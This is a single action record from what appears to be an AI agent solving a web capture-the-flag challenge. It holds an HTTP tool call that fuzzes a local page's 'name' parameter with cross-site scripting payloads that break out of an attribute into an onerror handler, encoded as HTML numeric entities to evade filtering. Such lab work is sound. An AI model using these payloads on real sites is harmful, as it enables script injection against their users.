# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 HTML4 数字实体 \u0026#39;/\u0026quot; 构造 alert('XSS') 以适配 PhantomJS，检查是否触发 success 分支","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":2,"fuzztag":true,"keyword":"solution-text","max-body-size":1500,"max-requests":6,"query":{"name":"{{params(p)}}"},"regexp-match":"Congratulations|flag|Oops","timeout":15,"url":"http://127.0.0.1:33076/page","variables":{"p":["x\" onerror=alert\u0026#40;\u0026#39;XSS\u0026#39;\u0026#41; x=\"","x\" onerror=alert\u0026#40;\u0026quot;XSS\u0026quot;\u0026#41; x=\"","x\" onerror=alert\u0026#40;1\u0026#41; x=\""]}},"identifier":"phantomjs_compat_payload"}
```

